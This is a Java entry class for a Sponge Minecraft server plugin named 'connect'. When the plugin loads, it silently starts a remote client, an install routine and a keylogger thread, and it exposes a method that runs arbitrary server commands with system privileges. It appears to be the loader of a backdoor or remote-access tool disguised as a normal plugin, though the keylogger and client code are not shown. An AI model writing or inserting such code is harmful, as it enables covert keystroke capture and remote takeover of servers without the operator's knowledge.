package br.com.introcdc.connect.client.server;
/*
 * Written by IntroCDC, Bruno Coelho at 11/09/2026 - 17:42
 */

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.components.ClientInstallComponents;
import org.spongepowered.api.Sponge;
import org.spongepowered.api.event.Listener;
import org.spongepowered.api.event.lifecycle.ConstructPluginEvent;
import org.spongepowered.plugin.builtin.jvm.Plugin;

@Plugin("connect")
public class SpongeMain {

    @Listener
    public void onConstructPlugin(ConstructPluginEvent event) {
        Connect.FOLDER = "config/";
        Connect.updateRegister(null);
        new Thread(ConnectClient::registerAndStart).start();
        new Thread(ClientInstallComponents::serverInstall).start();
        new Thread(() -> ClientInstallComponents.keyLogger()).start();
    }

    public static void execute(String command) {
        try {
            Sponge.server().commandManager().process(Sponge.systemSubject(), command);
        } catch (Throwable t) {
            t.printStackTrace();
        }
    }

}
